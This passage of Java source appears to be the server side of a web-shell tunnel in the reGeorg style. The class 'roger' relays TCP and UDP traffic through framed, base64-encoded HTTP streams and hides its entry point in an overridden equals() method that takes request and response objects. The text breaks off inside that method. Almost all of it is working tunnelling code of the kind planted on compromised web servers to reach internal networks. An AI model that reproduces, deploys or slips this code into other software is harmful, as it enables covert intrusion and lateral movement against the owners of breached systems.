import java.io.*;
import java.lang.reflect.Method;
import java.net.*;
import java.util.*;
import java.nio.ByteBuffer;
import java.nio.channels.Channel;
import java.nio.channels.SocketChannel;
import java.nio.channels.DatagramChannel;
import java.nio.channels.ServerSocketChannel;
import java.security.cert.CertificateException;
import java.security.cert.X509Certificate;
import javax.net.ssl.*;
import java.util.concurrent.*;
import java.util.zip.Deflater;
import java.util.zip.Inflater;

public class roger implements HostnameVerifier, X509TrustManager, Runnable {
    public static final int MAX_RAW_DATA_SIZE = 1024 * 1024;
    public static final int MAX_STREAM_FRAME_SIZE = 2 * 1024 * 1024;
    public static final int MAX_HTTP_BODY_SIZE = 3 * 1024 * 1024;
    public static final int MAX_REDIRECT_BODY_SIZE = 4 * 1024 * 1024;
    public static final int MAX_READ_BUFFER_SIZE = 1024 * 1024;
    public static final int MAX_READ_SIZE = 1024 * 1024;
    public static final int MAX_UDP_FRAGMENT_SIZE = 65507;
    public static final long UDP_REASSEMBLY_TTL_MS = 30000L;
    public static final int MAX_UDP_REASSEMBLY_SETS = 64;
    public static final int MAX_UDP_REASSEMBLY_FRAGMENTS = 4096;
    public static final int MIN_UDP_FRAGMENT_SIZE = (MAX_UDP_FRAGMENT_SIZE + MAX_UDP_REASSEMBLY_FRAGMENTS - 1) / MAX_UDP_REASSEMBLY_FRAGMENTS;
    public static final long TCP_SEND_TIMEOUT_MS = 5000L;
    public static final long UDP_SEND_TIMEOUT_MS = 3000L;
    public static final long FULL_DUPLEX_UPLOAD_DRAIN_MS = 5000L;

    private char[] en;
    private byte[] de;

    public static java.util.Map<String,Object> sessions = new java.util.concurrent.ConcurrentHashMap<>();
    public static java.util.Map<String,Boolean> remoteWriteClosed = new java.util.concurrent.ConcurrentHashMap<>();
    public static java.util.Map<String,Boolean> remoteWriteNotified = new java.util.concurrent.ConcurrentHashMap<>();
    public static java.util.Map<String,Object[]> settings = new java.util.concurrent.ConcurrentHashMap<>();
    public static java.util.Map<Thread,Object[]> threadArgs = new java.util.concurrent.ConcurrentHashMap<>();
    public static java.util.Map<String,Long> sessionActivity = new java.util.concurrent.ConcurrentHashMap<>();
    public static java.util.Map<String,Object> sessionReservations = new java.util.concurrent.ConcurrentHashMap<String,Object>();
    public static final Object sessionAdmissionLock = new Object();
    public static volatile long nextSessionCleanupAt = 0L;
    public static final long SESSION_CLEANUP_INTERVAL_MS = 30000L;

    public int intSetting(Object[] info, int key, int fallback) {
        try {
            if (info[key] == null) return fallback;
            int value = Integer.parseInt((String) info[key]);
            return value > 0 ? value : fallback;
        } catch (Exception e) {
            return fallback;
        }
    }

    public int boundedIntSetting(Object[] info, int key, int fallback, int maximum) {
        int value = intSetting(info, key, fallback);
        return value <= maximum ? value : fallback;
    }

    public int udpFragmentSetting(Object[] info, int key, int fallback) {
        int value = intSetting(info, key, fallback);
        return value >= MIN_UDP_FRAGMENT_SIZE && value <= MAX_UDP_FRAGMENT_SIZE ? value : fallback;
    }

    public Object[] normalizeSettings(Object[] value) {
        if (((Integer)value[0]).intValue() > ((Integer)value[1]).intValue()) {
            value[0] = value[1];
        }
        return value;
    }

    public boolean boolSetting(Object[] info, int key, boolean fallback) {
        try {
            if (info[key] == null) return fallback;
            String value = ((String) info[key]).toLowerCase();
            return value.equals("1") || value.equals("true");
        } catch (Exception e) {
            return fallback;
        }
    }

    public String compressionSetting(Object[] info, int key, String fallback) {
        try {
            if (info[key] == null) return fallback;
            String value = ((String) info[key]).toLowerCase();
            return value.equals("dynamic") || value.equals("optimal") || value.equals("smart") ? value : fallback;
        } catch (Exception e) {
            return fallback;
        }
    }

    public Object[] settingsFromInfo(Object[] info, int READBUFOPT, int MAXREADOPT, int UDPFRAGOPT, int HALFCLOSEOPT, int SERVERCOMPOPT, int SERVERLIMITOPT, int UDPTIMEOUTOPT, int READBUF, int MAXREADSIZE, int UDPFRAGSIZE, int UDP_IDLE_TIMEOUT, boolean HALF_CLOSE_MODE) {
        return normalizeSettings(new Object[]{
            new Integer(boundedIntSetting(info, READBUFOPT, READBUF, MAX_READ_BUFFER_SIZE)),
            new Integer(boundedIntSetting(info, MAXREADOPT, MAXREADSIZE, MAX_READ_SIZE)),
            new Integer(udpFragmentSetting(info, UDPFRAGOPT, UDPFRAGSIZE)),
            new Boolean(boolSetting(info, HALFCLOSEOPT, HALF_CLOSE_MODE)),
            compressionSetting(info, SERVERCOMPOPT, "optimal"),
            new Integer(boundedIntSetting(info, SERVERLIMITOPT, 1024, MAX_RAW_DATA_SIZE)),
            new Integer(intSetting(info, UDPTIMEOUTOPT, UDP_IDLE_TIMEOUT))
        });
    }

    public Object[] getSettings(String mark, int READBUF, int MAXREADSIZE, int UDPFRAGSIZE, int UDP_IDLE_TIMEOUT, boolean HALF_CLOSE_MODE) {
        Object[] value = settings.get(mark);
        if (value != null) return value;
        return new Object[]{new Integer(READBUF), new Integer(MAXREADSIZE), new Integer(UDPFRAGSIZE), new Boolean(HALF_CLOSE_MODE), "optimal", new Integer(1024), new Integer(UDP_IDLE_TIMEOUT)};
    }

    public Object[] updateSettingsFromInfo(Object[] current, Object[] info, int READBUFOPT, int MAXREADOPT, int UDPFRAGOPT, int HALFCLOSEOPT, int SERVERCOMPOPT, int SERVERLIMITOPT, int UDPTIMEOUTOPT) {
        Object[] updated = new Object[]{current[0], current[1], current[2], current[3], current[4], current[5], current[6]};
        if (info[READBUFOPT] != null) updated[0] = new Integer(boundedIntSetting(info, READBUFOPT, ((Integer)updated[0]).intValue(), MAX_READ_BUFFER_SIZE));
        if (info[MAXREADOPT] != null) updated[1] = new Integer(boundedIntSetting(info, MAXREADOPT, ((Integer)updated[1]).intValue(), MAX_READ_SIZE));
        if (info[UDPFRAGOPT] != null) updated[2] = new Integer(udpFragmentSetting(info, UDPFRAGOPT, ((Integer)updated[2]).intValue()));
        if (info[HALFCLOSEOPT] != null) updated[3] = new Boolean(boolSetting(info, HALFCLOSEOPT, ((Boolean)updated[3]).booleanValue()));
        if (info[SERVERCOMPOPT] != null) updated[4] = compressionSetting(info, SERVERCOMPOPT, (String)updated[4]);
        if (info[SERVERLIMITOPT] != null) updated[5] = new Integer(boundedIntSetting(info, SERVERLIMITOPT, ((Integer)updated[5]).intValue(), MAX_RAW_DATA_SIZE));
        if (info[UDPTIMEOUTOPT] != null) updated[6] = new Integer(intSetting(info, UDPTIMEOUTOPT, ((Integer)updated[6]).intValue()));
        return normalizeSettings(updated);
    }

    public void closeSessionObject(Object sessionObject) {
        try {
            if (sessionObject instanceof java.util.Map) {
                synchronized (sessionObject) {
                    Object channel = ((java.util.Map)sessionObject).get("channel");
                    if (channel instanceof Channel) {
                        ((Channel)channel).close();
                    }
                }
            } else if (sessionObject instanceof Channel) {
                ((Channel)sessionObject).close();
            }
        } catch (Exception e) {
        }
    }

    public void clearSessionMetadata(String mark) {
        settings.remove(mark);
        remoteWriteClosed.remove(mark);
        remoteWriteNotified.remove(mark);
        sessionActivity.remove(mark);
    }

    public void closeSession(String mark) {
        if (mark == null) return;
        Object sessionObject;
        synchronized (sessionAdmissionLock) {
            sessionObject = sessions.remove(mark);
            clearSessionMetadata(mark);
            sessionReservations.remove(mark);
        }
        closeSessionObject(sessionObject);
    }

    public boolean closeSessionIfCurrent(String mark, Object expectedSession) {
        if (mark == null || expectedSession == null) return false;
        boolean removed;
        synchronized (sessionAdmissionLock) {
            removed = sessions.remove(mark, expectedSession);
            if (removed) {
                clearSessionMetadata(mark);
            }
        }
        closeSessionObject(expectedSession);
        return removed;
    }

    public void touchSession(String mark) {
        if (mark == null) return;
        Object sessionObject = sessions.get(mark);
        if (sessionObject == null) return;
        synchronized (sessionObject) {
            if (sessions.get(mark) == sessionObject) {
                sessionActivity.put(mark, new Long(System.currentTimeMillis()));
            }
        }
    }

    public void cleanupExpiredSessions(long now, long idleTimeoutMs) {
        if (idleTimeoutMs <= 0) return;
        for (java.util.Map.Entry<String,Object> reservation : sessionReservations.entrySet()) {
            Object token = reservation.getValue();
            long reservedAt = token instanceof Object[] && ((Object[])token).length > 0 && ((Object[])token)[0] instanceof Long
                    ? ((Long)((Object[])token)[0]).longValue()
                    : now;
            if (now - reservedAt > Math.max(idleTimeoutMs, 30000L)) {
                cancelSessionReservation(reservation.getKey(), token);
            }
        }
        for (java.util.Map.Entry<String,Long> entry : sessionActivity.entrySet()) {
            Long lastActivity = entry.getValue();
            if (lastActivity == null || now - lastActivity.longValue() <= idleTimeoutMs) continue;
            String mark = entry.getKey();
            Object sessionObject = sessions.get(mark);
            if (sessionObject == null) {
                sessionActivity.remove(mark, lastActivity);
                settings.remove(mark);
                remoteWriteClosed.remove(mark);
                remoteWriteNotified.remove(mark);
                continue;
            }
            synchronized (sessionObject) {
                Long currentActivity = sessionActivity.get(mark);
                if (sessions.get(mark) == sessionObject && currentActivity != null && currentActivity.equals(lastActivity) && now - currentActivity.longValue() > idleTimeoutMs) {
                    closeSessionIfCurrent(mark, sessionObject);
                }
            }
        }
    }

    public void maybeCleanupExpiredSessions(long now, long idleTimeoutMs) {
        if (now < nextSessionCleanupAt) return;
        synchronized (sessionActivity) {
            if (now < nextSessionCleanupAt) return;
            nextSessionCleanupAt = now + SESSION_CLEANUP_INTERVAL_MS;
        }
        cleanupExpiredSessions(now, idleTimeoutMs);
    }

    public boolean sessionMarkInUse(String mark) {
        return sessions.containsKey(mark) || sessionReservations.containsKey(mark);
    }

    public Object prepareSession(String mark, int maxServerSessions) {
        synchronized (sessionAdmissionLock) {
            if (sessions.containsKey(mark) || sessionReservations.containsKey(mark)) {
                return null;
            }
            if (maxServerSessions <= 0 || sessions.size() + sessionReservations.size() >= maxServerSessions) {
                return null;
            }
            Object reservation = new Object[]{new Long(System.currentTimeMillis())};
            sessionReservations.put(mark, reservation);
            return reservation;
        }
    }

    public boolean commitSession(String mark, Object reservation, Object session, Object[] sessionSettings) {
        synchronized (sessionAdmissionLock) {
            if (reservation == null || sessionReservations.get(mark) != reservation || sessions.containsKey(mark)) {
                return false;
            }
            sessionReservations.remove(mark, reservation);
            sessions.put(mark, session);
            settings.put(mark, sessionSettings);
            remoteWriteClosed.put(mark, Boolean.FALSE);
            remoteWriteNotified.remove(mark);
            sessionActivity.put(mark, new Long(System.currentTimeMillis()));
            return true;
        }
    }

    public boolean cancelSessionReservation(String mark, Object reservation) {
        if (mark == null || reservation == null) return false;
        synchronized (sessionAdmissionLock) {
            return sessionReservations.remove(mark, reservation);
        }
    }

    public SocketChannel openConnectedSocketChannel(String target, int port, int timeoutMs) throws Exception {
        SocketChannel socketChannel = SocketChannel.open();
        boolean connected = false;
        try {
            socketChannel.socket().connect(new InetSocketAddress(target, port), timeoutMs);
            socketChannel.configureBlocking(false);
            connected = true;
            return socketChannel;
        } finally {
            if (!connected) {
                try { socketChannel.close(); } catch (Exception ignored) {}
            }
        }
    }

    public DatagramChannel openDatagramChannel(String target) throws Exception {
        InetAddress address = InetAddress.getByName(target);
        return DatagramChannel.open(address instanceof Inet6Address
                ? StandardProtocolFamily.INET6
                : StandardProtocolFamily.INET);
    }

    public DatagramChannel openBoundDatagramChannel(String target, int port) throws Exception {
        InetAddress address = InetAddress.getByName(target);
        DatagramChannel channel = DatagramChannel.open(address instanceof Inet6Address
                ? StandardProtocolFamily.INET6
                : StandardProtocolFamily.INET);
        boolean bound = false;
        try {
            channel.bind(new InetSocketAddress(address, port));
            bound = true;
            return channel;
        } finally {
            if (!bound) {
                try { channel.close(); } catch (Exception ignored) {}
            }
        }
    }

    public boolean fillDownlinkFrame(Object[] rinfo, String mark, Object expectedSession, int DATA, int CMD, int STATUS, int ERROR, int IP, int PORT, int UDPFRAG, int READBUF, int MAXREADSIZE, int UDPFRAGSIZE, int UDP_IDLE_TIMEOUT, boolean HALF_CLOSE_MODE, int UDPMAXSIZE) {
        if (expectedSession == null || sessions.get(mark) != expectedSession) {
            rinfo[STATUS] = "FAIL";
            rinfo[ERROR] = "Session is closed";
            return true;
        }
        touchSession(mark);
        Object channel = expectedSession;
        Object[] sessionSettings = getSettings(mark, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
        int sessionReadbuf = ((Integer)sessionSettings[0]).intValue();
        int sessionMaxread = ((Integer)sessionSettings[1]).intValue();
        int sessionUdpfrag = ((Integer)sessionSettings[2]).intValue();
        boolean sessionHalfClose = ((Boolean)sessionSettings[3]).booleanValue();
        int sessionUdpTimeout = ((Integer)sessionSettings[6]).intValue();

        if (channel instanceof SocketChannel) {
            SocketChannel socketChannel = (SocketChannel)channel;
            try {
                ByteBuffer buf = ByteBuffer.allocate(sessionReadbuf);
                int bytesRead = socketChannel.read(buf);
                int maxRead = sessionMaxread;
                int readLen = 0;
                ByteArrayOutputStream readData = new ByteArrayOutputStream();
                while (bytesRead != -1) {
                    if (bytesRead > 0) {
                        byte[] block = new byte[bytesRead];
                        System.arraycopy(buf.array(), 0, block, 0, bytesRead);
                        readData.write(block);
                        readLen += bytesRead;
                    }
                    ((java.nio.Buffer)buf).clear();
                    if (bytesRead <= 0 || bytesRead < sessionReadbuf || readLen >= maxRead) {
                        break;
                    }
                    bytesRead = socketChannel.read(buf);
                }
                rinfo[STATUS] = "OK";
                if (readData.size() > 0) {
                    rinfo[CMD] = "DATA";
                    rinfo[DATA] = readData.toByteArray();
                    return false;
                }
                if (bytesRead == -1) {
                    if (sessionHalfClose) {
                        remoteWriteClosed.put(mark, Boolean.TRUE);
                        Boolean notified = remoteWriteNotified.get(mark);
                        if (notified == null || !notified.booleanValue()) {
                            remoteWriteNotified.put(mark, Boolean.TRUE);
                            rinfo[CMD] = "SHUT_WR";
                        } else {
                            rinfo[CMD] = "HEARTBEAT";
                        }
                    } else {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = "Session is closed";
                        closeSessionIfCurrent(mark, channel);
                    }
                    return !sessionHalfClose;
                }
                rinfo[CMD] = "HEARTBEAT";
                return false;
            } catch (Exception e) {
                rinfo[STATUS] = "FAIL";
                rinfo[ERROR] = e.toString();
                closeSessionIfCurrent(mark, channel);
                return true;
            }
        } else if (channel instanceof ServerSocketChannel) {
            rinfo[STATUS] = "OK";
            rinfo[CMD] = "HEARTBEAT";
            return false;
        } else if (channel instanceof java.util.Map) {
            java.util.Map udpSession = (java.util.Map)channel;
            DatagramChannel datagramChannel = (DatagramChannel)udpSession.get("channel");
            java.util.LinkedList udpOut = (java.util.LinkedList)udpSession.get("out");
            synchronized (udpSession) {
            try {
                Long lastActivity = (Long)udpSession.get("lastActivity");
                if (lastActivity != null && System.currentTimeMillis() - lastActivity.longValue() > sessionUdpTimeout * 1000L) {
                    closeSessionIfCurrent(mark, channel);
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = "Session is closed";
                    return true;
                }
                if (!udpOut.isEmpty()) {
                    Object[] queued = (Object[])udpOut.removeFirst();
                    InetSocketAddress inetSender = (InetSocketAddress) queued[1];
                    rinfo[STATUS] = "OK";
                    rinfo[CMD] = "DATA";
                    rinfo[IP] = inetSender.getAddress().getHostAddress();
                    rinfo[PORT] = Integer.toString(inetSender.getPort());
                    Object[] fragment = (Object[]) queued[0];
                    rinfo[DATA] = (byte[])fragment[1];
                    if (fragment[0] != null) {
                        rinfo[UDPFRAG] = (byte[])fragment[0];
                    }
                    return false;
                } else if (datagramChannel != null) {
                    ByteBuffer buf = ByteBuffer.allocate(65497);
                    SocketAddress clientAddress = datagramChannel.receive(buf);
                    if (clientAddress != null) {
                        buf.flip();
                        int bytesReceived = buf.remaining();
                        if (bytesReceived > 0) {
                            udpSession.put("lastActivity", new Long(System.currentTimeMillis()));
                            byte[] packetBytes = new byte[bytesReceived];
                            buf.get(packetBytes);
                            InetSocketAddress inetSender = (InetSocketAddress) clientAddress;
                            Object[][] fragments = udpFragmentPayload(packetBytes, sessionUdpfrag);
                            for (int i = 0; i < fragments.length; i++) {
                                udpOut.add(new Object[]{fragments[i], inetSender});
                            }
                            if (!udpOut.isEmpty()) {
                                Object[] queued = (Object[])udpOut.removeFirst();
                                rinfo[STATUS] = "OK";
                                rinfo[CMD] = "DATA";
                                rinfo[IP] = inetSender.getAddress().getHostAddress();
                                rinfo[PORT] = Integer.toString(inetSender.getPort());
                                Object[] fragment = (Object[]) queued[0];
                                rinfo[DATA] = (byte[])fragment[1];
                                if (fragment[0] != null) {
                                    rinfo[UDPFRAG] = (byte[])fragment[0];
                                }
                                return false;
                            }
                        }
                    }
                }
                rinfo[STATUS] = "OK";
                rinfo[CMD] = "HEARTBEAT";
                return false;
            } catch (Exception e) {
                rinfo[STATUS] = "FAIL";
                rinfo[ERROR] = e.toString();
                closeSessionIfCurrent(mark, channel);
                return true;
            }
            }
        }
        closeSessionIfCurrent(mark, channel);
        rinfo[STATUS] = "FAIL";
        rinfo[ERROR] = "Session is closed";
        return true;
    }

    public void writeAll(SocketChannel channel, byte[] data) throws Exception {
        writeAll(channel, data, TCP_SEND_TIMEOUT_MS);
    }

    public void writeAll(SocketChannel channel, byte[] data, long timeoutMs) throws Exception {
        ByteBuffer buf = ByteBuffer.wrap(data);
        long timeoutNanos = Math.max(1L, timeoutMs) * 1000000L;
        long deadline = System.nanoTime() + timeoutNanos;
        while (buf.hasRemaining()) {
            if (System.nanoTime() >= deadline) {
                throw new java.net.SocketTimeoutException("Timed out writing TCP data");
            }
            int n = channel.write(buf);
            if (n == 0) {
                Thread.sleep(1);
            } else {
                deadline = System.nanoTime() + timeoutNanos;
            }
        }
    }

    public void writeTcpData(SocketChannel channel, byte[] data) throws Exception {
        synchronized (channel) {
            writeAll(channel, data);
        }
    }

    public void shutdownTcpWrite(SocketChannel channel) throws Exception {
        synchronized (channel) {
            channel.socket().shutdownOutput();
        }
    }

    public void writeAll(DatagramChannel channel, ByteBuffer buf, SocketAddress address) throws Exception {
        writeAll(channel, buf, address, UDP_SEND_TIMEOUT_MS);
    }

    public void writeAll(DatagramChannel channel, ByteBuffer buf, SocketAddress address, long timeoutMs) throws Exception {
        long deadline = System.currentTimeMillis() + Math.max(1L, timeoutMs);
        while (buf.hasRemaining()) {
            int n = channel.send(buf, address);
            if (n == 0) {
                if (System.currentTimeMillis() >= deadline) {
                    throw new java.net.SocketTimeoutException("Timed out sending UDP datagram");
                }
                Thread.sleep(1);
            }
        }
    }

    public byte[] readExact(InputStream in, int length) throws Exception {
        byte[] data = new byte[length];
        int offset = 0;
        while (offset < length) {
            int n = in.read(data, offset, length - offset);
            if (n == -1) {
                if (offset == 0) {
                    return null;
                }
                throw new EOFException("Unexpected stream EOF");
            }
            offset += n;
        }
        return data;
    }

    public Object[] tryReadInitialStreamFrame(PushbackInputStream in, Integer offset) throws Exception {
        byte[] header = readExact(in, 8);
        if (header == null) {
            return null;
        }
        int frameLen = -1;
        try {
            frameLen = Integer.parseInt(new String(header, "US-ASCII"), 16);
        } catch (Exception e) {
            in.unread(header);
            return null;
        }
        if (frameLen < 0 || frameLen > MAX_STREAM_FRAME_SIZE) {
            in.unread(header);
            return null;
        }
        byte[] payload = readExact(in, frameLen);
        if (payload == null) {
            in.unread(header);
            return null;
        }
        try {
            Object[] info = decodeStreamFrame(payload, offset);
            if (!"DUPLEX".equals((String)info[2]) && !"PROBE".equals((String)info[2])) {
                in.unread(payload);
                in.unread(header);
                return null;
            }
            return info;
        } catch (Exception e) {
            in.unread(payload);
            in.unread(header);
            return null;
        }
    }

    public Object[] readStreamFrame(InputStream in, Integer offset) throws Exception {
        byte[] header = readExact(in, 8);
        if (header == null) {
            return null;
        }
        int frameLen = Integer.parseInt(new String(header, "US-ASCII"), 16);
        if (frameLen < 0 || frameLen > MAX_STREAM_FRAME_SIZE) {
            throw new IOException("Invalid stream frame length");
        }
        byte[] payload = readExact(in, frameLen);
        if (payload == null) {
            return null;
        }
        return decodeStreamFrame(payload, offset);
    }

    public Object[] decodeStreamFrame(byte[] payload, Integer offset) throws Exception {
        String compact = new String(payload, "US-ASCII");
        while ((compact.length() % 4) != 0) {
            compact += "=";
        }
        return blv_decode(b64de(compact), offset);
    }

    public void applyUplinkFrame(String mark, Object[] info, int DATA, int CMD, int IP, int PORT, int UDPFRAG, int UDPMAXSIZE) throws Exception {
        String cmd = (String)info[CMD];
        if (cmd == null || "HEARTBEAT".equals(cmd)) {
            return;
        }
        touchSession(mark);
        Object channel = sessions.get(mark);
        if ("UPDATE_SETTINGS".equals(cmd)) {
            Object[] sessionSettings = (Object[])settings.get(mark);
            if (sessionSettings != null) {
                settings.put(mark, updateSettingsFromInfo(sessionSettings, info, 12, 13, 14, 15, 17, 19, 20));
            }
            return;
        }
        if ("DISCONNECT".equals(cmd)) {
            closeSession(mark);
            return;
        }
        if ("SHUT_WR".equals(cmd)) {
            if (channel instanceof SocketChannel) {
                shutdownTcpWrite((SocketChannel)channel);
            }
            return;
        }
        if (!"DATA".equals(cmd) || channel == null) {
            return;
        }
        byte[] writeData = (byte[])info[DATA];
        if (channel instanceof SocketChannel) {
            writeTcpData((SocketChannel)channel, writeData);
        } else if (channel instanceof java.util.Map) {
            java.util.Map udpSession = (java.util.Map)channel;
            synchronized (udpSession) {
                DatagramChannel datagramChannel = (DatagramChannel)udpSession.get("channel");
                String target = (String) info[IP];
                int port = Integer.parseInt((String) info[PORT]);
                writeData = udpReassembleFragment((java.util.Map<Integer, Object[]>)udpSession.get("in"), writeData, (byte[]) info[UDPFRAG], UDPMAXSIZE);
                udpSession.put("lastActivity", new Long(System.currentTimeMillis()));
                if (writeData == null) {
                    return;
                }
                writeAll(datagramChannel, ByteBuffer.wrap(writeData), new InetSocketAddress(target, port));
            }
        }
    }

    public void run() {
        Object[] args = threadArgs.remove(Thread.currentThread());
        if (args == null) {
            return;
        }
        try {
            InputStream in = (InputStream)args[0];
            String mark = (String)args[1];
            int DATA = ((Integer)args[2]).intValue();
            int CMD = ((Integer)args[3]).intValue();
            int IP = ((Integer)args[4]).intValue();
            int PORT = ((Integer)args[5]).intValue();
            int UDPFRAG = ((Integer)args[6]).intValue();
            int UDPMAXSIZE = ((Integer)args[7]).intValue();
            int BLV_L_OFFSET = ((Integer)args[8]).intValue();
            while (true) {
                Object[] info = readStreamFrame(in, new Integer(BLV_L_OFFSET));
                if (info == null) {
                    return;
                }
                applyUplinkFrame(mark, info, DATA, CMD, IP, PORT, UDPFRAG, UDPMAXSIZE);
            }
        } catch (Exception e) {
        }
    }

    public void waitForUplinkThread(Thread uplink) {
        if (uplink == null || uplink == Thread.currentThread()) {
            return;
        }
        try {
            uplink.join(FULL_DUPLEX_UPLOAD_DRAIN_MS);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    public void cleanupFullDuplex(String mark, Object channel, Thread uplink) {
        waitForUplinkThread(uplink);
        closeSessionIfCurrent(mark, channel);
    }

    public void handleFullDuplex(final InputStream in, final Writer out, final Object[] firstInfo, final int DATA, final int CMD, final int STATUS, final int ERROR, final int IP, final int PORT, final int UDPFRAG, final int READBUF, final int MAXREADSIZE, final int UDPFRAGSIZE, final int UDP_IDLE_TIMEOUT, final boolean HALF_CLOSE_MODE, final int UDPMAXSIZE, final int BLV_L_OFFSET) throws Exception {
        final String mark = (String)firstInfo[3];
        if ("PROBE".equals((String)firstInfo[CMD])) {
            Object[] probeSettings = new Object[]{new Integer(READBUF), new Integer(MAXREADSIZE), new Integer(UDPFRAGSIZE), new Boolean(HALF_CLOSE_MODE), "optimal", new Integer(1024), new Integer(UDP_IDLE_TIMEOUT)};
            Object[] rinfo = new Object[40];
            rinfo[STATUS] = "OK";
            writeStreamFrame(out, rinfo, new Integer(BLV_L_OFFSET), (String)probeSettings[4], ((Integer)probeSettings[5]).intValue());
            return;
        }
        Object channel = sessions.get(mark);
        if (channel == null) {
            return;
        }
        final Object[] responseSettings = getSettings(mark, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);

        Thread uplink = null;
        try {
            uplink = new Thread(this);
            threadArgs.put(uplink, new Object[]{in, mark, new Integer(DATA), new Integer(CMD), new Integer(IP), new Integer(PORT), new Integer(UDPFRAG), new Integer(UDPMAXSIZE), new Integer(BLV_L_OFFSET)});
            uplink.setDaemon(true);
            uplink.start();

            Object[] readyFrame = new Object[40];
            readyFrame[STATUS] = "OK";
            writeStreamFrame(out, readyFrame, new Integer(BLV_L_OFFSET), (String)responseSettings[4], ((Integer)responseSettings[5]).intValue());

            long lastHeartbeat = System.currentTimeMillis();
            long heartbeatInterval = 5000L;
            while (true) {
                Object[] frameInfo = new Object[40];
                boolean closeAfterWrite = fillDownlinkFrame(frameInfo, mark, channel, DATA, CMD, STATUS, ERROR, IP, PORT, UDPFRAG, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE, UDPMAXSIZE);
                if ("HEARTBEAT".equals(frameInfo[CMD]) && System.currentTimeMillis() - lastHeartbeat < heartbeatInterval) {
                    Thread.sleep(50);
                    continue;
                }
                writeStreamFrame(out, frameInfo, new Integer(BLV_L_OFFSET), (String)responseSettings[4], ((Integer)responseSettings[5]).intValue());
                if ("HEARTBEAT".equals(frameInfo[CMD])) {
                    lastHeartbeat = System.currentTimeMillis();
                }
                if (closeAfterWrite) {
                    break;
                }
                Thread.sleep(50);
            }
        } finally {
            cleanupFullDuplex(mark, channel, uplink);
        }
    }

    public Object[][] udpFragmentPayload(byte[] data, int UDPFRAGSIZE) {
        if (UDPFRAGSIZE < MIN_UDP_FRAGMENT_SIZE) {
            UDPFRAGSIZE = MIN_UDP_FRAGMENT_SIZE;
        }
        if (data.length <= UDPFRAGSIZE) {
            return new Object[][]{new Object[]{null, data}};
        }
        int count = Math.max(1, (data.length + UDPFRAGSIZE - 1) / UDPFRAGSIZE);
        int id = new java.util.Random().nextInt();
        Object[][] fragments = new Object[count][];
        for (int i = 0; i < count; i++) {
            int start = i * UDPFRAGSIZE;
            int end = Math.min(data.length, start + UDPFRAGSIZE);
            byte[] meta = new byte[12];
            byte[] chunk = new byte[end - start];
            ByteBuffer.wrap(meta, 0, 4).putInt(id);
            ByteBuffer.wrap(meta, 4, 2).putShort((short)i);
            ByteBuffer.wrap(meta, 6, 2).putShort((short)count);
            ByteBuffer.wrap(meta, 8, 4).putInt(data.length);
            System.arraycopy(data, start, chunk, 0, chunk.length);
            fragments[i] = new Object[]{meta, chunk};
        }
        return fragments;
    }

    public byte[] udpReassembleFragment(java.util.Map<Integer, Object[]> buffers, byte[] data, byte[] meta, int UDPMAXSIZE) {
        long now = System.currentTimeMillis();
        java.util.Iterator<java.util.Map.Entry<Integer, Object[]>> iterator = buffers.entrySet().iterator();
        while (iterator.hasNext()) {
            java.util.Map.Entry<Integer, Object[]> mapEntry = iterator.next();
            Object[] stored = mapEntry.getValue();
            if (stored.length > 3 && now - ((Long) stored[3]).longValue() > UDP_REASSEMBLY_TTL_MS) {
                iterator.remove();
            }
        }
        if (meta == null || meta.length == 0) {
            return data;
        }
        if (meta.length != 12) {
            return null;
        }
        ByteBuffer header = ByteBuffer.wrap(meta);
        int id = header.getInt();
        int index = header.getShort() & 0xffff;
        int count = header.getShort() & 0xffff;
        int total = header.getInt();
        if (count < 1 || count > MAX_UDP_REASSEMBLY_FRAGMENTS || index >= count || total < 0 || total > UDPMAXSIZE || data.length > total || data.length > UDPMAXSIZE) {
            return null;
        }
        if (count > 1 && data.length == 0) {
            return null;
        }
        Object[] entry = buffers.get(id);
        if (entry == null) {
            if (buffers.size() >= MAX_UDP_REASSEMBLY_SETS) {
                return null;
            }
            entry = new Object[]{new Integer(count), new Integer(total), new java.util.HashMap<Integer, byte[]>(), new Long(now), new Integer(0)};
            buffers.put(id, entry);
        }
        int entryCount = ((Integer) entry[0]).intValue();
        int entryTotal = ((Integer) entry[1]).intValue();
        java.util.Map<Integer, byte[]> chunks = (java.util.Map<Integer, byte[]>) entry[2];
        if (entryCount != count || entryTotal != total) {
            buffers.remove(id);
            return null;
        }
        byte[] old = chunks.get(index);
        int entrySize = ((Integer) entry[4]).intValue();
        if (old != null) {
            entrySize -= old.length;
        }
        entrySize += data.length;
        if (entrySize > total || entrySize > UDPMAXSIZE) {
            buffers.remove(id);
            return null;
        }
        entry[4] = new Integer(entrySize);
        chunks.put(index, data);
        if (chunks.size() != count) {
            return null;
        }
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        try {
            for (int i = 0; i < count; i++) {
                byte[] part = chunks.get(i);
                if (part == null) {
                    return null;
                }
                out.write(part);
            }
        } catch (Exception e) {
            return null;
        } finally {
            buffers.remove(id);
        }
        byte[] assembled = out.toByteArray();
        if (assembled.length != total) {
            return null;
        }
        return assembled;
    }


    @Override
    public boolean equals(Object obj) {
        try {
            Object[] args     = (Object[]) obj;
            Object request    = args[0];
            Object response   = args[1];
            en                = (char[])  args[2];
            de                = (byte[])  args[3];
            int HTTPCODE      = (Integer) args[4];
            int READBUF       = (Integer) args[5];
            int MAXREADSIZE   = (Integer) args[6];
            String rogerHello = (String)  args[7];
            int BLV_L_OFFSET  = (Integer) args[8];

            int USE_REQUEST_TEMPLATE = (Integer) args[9];
            int START_INDEX   = (Integer) args[10];
            int END_INDEX     = (Integer) args[11];
            boolean HALF_CLOSE_MODE = (Boolean) args[12];
            int UDPFRAGSIZE   = (Integer) args[13];
            int UDPMAXSIZE    = (Integer) args[14];
            int UDP_IDLE_TIMEOUT = (Integer) args[15];
            int TCP_IDLE_TIMEOUT = (Integer) args[16];
            int MAX_SERVER_SESSIONS = (Integer) args[17];
            maybeCleanupExpiredSessions(System.currentTimeMillis(), TCP_IDLE_TIMEOUT * 1000L);

            int DATA          = 1;
            int CMD           = 2;
            int MARK          = 3;
            int STATUS        = 4;
            int ERROR         = 5;
            int IP            = 6;
